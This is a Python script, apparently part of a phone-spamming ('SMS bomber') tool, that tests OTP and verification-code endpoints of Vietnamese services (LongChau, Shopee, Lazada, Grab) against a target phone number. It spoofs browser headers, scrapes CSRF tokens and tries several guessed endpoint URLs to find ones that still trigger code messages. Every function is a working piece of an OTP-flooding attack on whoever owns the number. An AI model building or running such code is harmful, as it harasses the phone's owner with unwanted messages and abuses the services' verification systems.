"""
Debug script v2: Test VN spammers with corrected URLs.
"""
import sys
import uuid
import httpx

PHONE = sys.argv[1] if len(sys.argv) > 1 else "0385992411"
PHONE_84 = PHONE.replace("+84", "84") if PHONE.startswith("+84") else ("84" + PHONE[1:] if PHONE.startswith("0") else PHONE)
PHONE_NO_PREFIX = PHONE[1:] if PHONE.startswith("0") else (PHONE[2:] if PHONE.startswith("84") else PHONE)

print(f"\n=== Debug v2 for: {PHONE} (84: {PHONE_84}) ===\n")

HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
    "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
}


def test_longchau():
    print("--- LongChau ---")
    url = "https://api.nhathuoclongchau.com.vn/lccus/is/user/v2/send-verification"
    h = {**HEADERS, "Origin": "https://nhathuoclongchau.com.vn", "Referer": "https://nhathuoclongchau.com.vn/"}
    payload = {"phoneNumber": PHONE, "otpType": 0, "fromSys": "WEBKHLC"}
    try:
        r = httpx.post(url, json=payload, headers=h, timeout=10)
        print(f"  Status: {r.status_code}")
        print(f"  Response: {r.text[:300]}")
    except Exception as e:
        print(f"  Error: {e}")


def test_shopee():
    print("--- Shopee (FIXED URL: /api/v4/otp/send_vcode) ---")
    url = "https://shopee.vn/api/v4/otp/send_vcode"
    h = {**HEADERS, "Origin": "https://shopee.vn", "Referer": "https://shopee.vn/buyer/login"}
    payload = {
        "phone": PHONE_84,
        "force_channel": True,
        "operation": 8,
        "channel": 5,
        "supported_channels": [1, 2, 3, 6, 0, 5],
        "support_session": True,
        "m_token": "",
        "captcha_signature": "",
        "captcha_id": "",
        "client_identifier": {},
    }
    try:
        r = httpx.post(url, json=payload, headers=h, timeout=10)
        print(f"  Status: {r.status_code}")
        print(f"  Response: {r.text[:300]}")
    except Exception as e:
        print(f"  Error: {e}")


def test_lazada():
    print("--- Lazada (trying multiple URLs) ---")
    h = {**HEADERS, "Origin": "https://member.lazada.vn", "Referer": "https://member.lazada.vn/user/login"}
    payload = {
        "type": "OTP_LOGIN",
        "pageSource": "pc_login_popup",
        "lzdAppVersion": "1.0",
        "X-CSRF-TOKEN": "",
        "innerPageSource": "NEW_lOGIN_SIGNUP",
        "resend": False,
        "phone": PHONE_NO_PREFIX,
        "deliveryType": "ZALO",
        "bizScene": "pc_login_popup",
        "checkRisk": True,
        "scene": "operateLimitDefault",
        "phonePrefixCode": "84",
    }

    urls = [
        "https://member.lazada.vn/user/api/sendPhoneCode",
        "https://member.lazada.vn/user/api/sendCode",
        "https://member.lazada.vn/user/api/send-otp",
        "https://member.lazada.vn/user/api/otp/send",
    ]

    with httpx.Client(follow_redirects=True, timeout=10) as client:
        # Get cookies first
        try:
            page = client.get("https://member.lazada.vn/user/login", headers=h)
            cookies = dict(page.cookies)
            csrf = ""
            for name, val in page.cookies.items():
                if "csrf" in name.lower() or "_tb_token_" in name.lower():
                    csrf = val
            payload["X-CSRF-TOKEN"] = csrf
            print(f"  CSRF: '{csrf[:30]}...'" if csrf else "  CSRF: (empty)")
            print(f"  Cookies: {list(cookies.keys())[:5]}")
        except Exception as e:
            print(f"  Page load error: {e}")

        for url in urls:
            try:
                r = client.post(url, json=payload, headers=h)
                print(f"  {url.split('/')[-1]}: {r.status_code} -> {r.text[:200]}")
            except Exception as e:
                print(f"  {url.split('/')[-1]}: Error {e}")


def test_grab():
    print("--- Grab (FIXED URL: partner-api.grab.com) ---")
    url = "https://partner-api.grab.com/grabid/v1/authnv4/login"
    h = {**HEADERS, "Origin": "https://food.grab.com", "Referer": "https://food.grab.com/"}
    session_id = str(uuid.uuid4())
    ctx_id = uuid.uuid4().hex
    request_id = str(uuid.uuid4())

    payload = {
        "challengeSessionID": session_id,
        "accountIdentifier": PHONE_84,
        "accountIdentifierType": "PHONE",
        "serviceID": "PASSENGER",
        "redirect": f"https://partner-api.grab.com/grabid/v1/oauth2/authorize?acr_values=service%3APASSENGER consent_ctx%3AcountryCode%3DVN&client_id=4ddf78ade8324462988fec5bfc5874c2&ctx_id={ctx_id}&code_challenge=PjBYPWr80RZi0qyew99faid40Oa35YhAkqKYQbmFtoI&code_challenge_method=S256&nonce=uBgvEbvRwNZ5TTVi&redirect_uri=https%3A%2F%2Ffood.grab.com%2Fauth%2Fcallback&response_type=code&scope=openid profile.read foodweb.order foodweb.rewards foodweb.get_enterprise_profile paysdk.pm.list&state=0aya8LO&request_id={request_id}&user_selection_done=true&remember_me=true",
        "metadataType": "PAX_WEBLOGIN",
        "metadata": {
            "ctxId": ctx_id,
            "clientId": "4ddf78ade8324462988fec5bfc5874c2",
            "jwtTxID": None,
            "ssoValidityInSecs": "5184000",
        },
    }
    try:
        r = httpx.post(url, json=payload, headers=h, timeout=15)
        print(f"  Status: {r.status_code}")
        print(f"  Response: {r.text[:300]}")
    except Exception as e:
        print(f"  Error: {e}")


for fn in [test_longchau, test_shopee, test_lazada, test_grab]:
    fn()
    print()

print("=== Done ===")
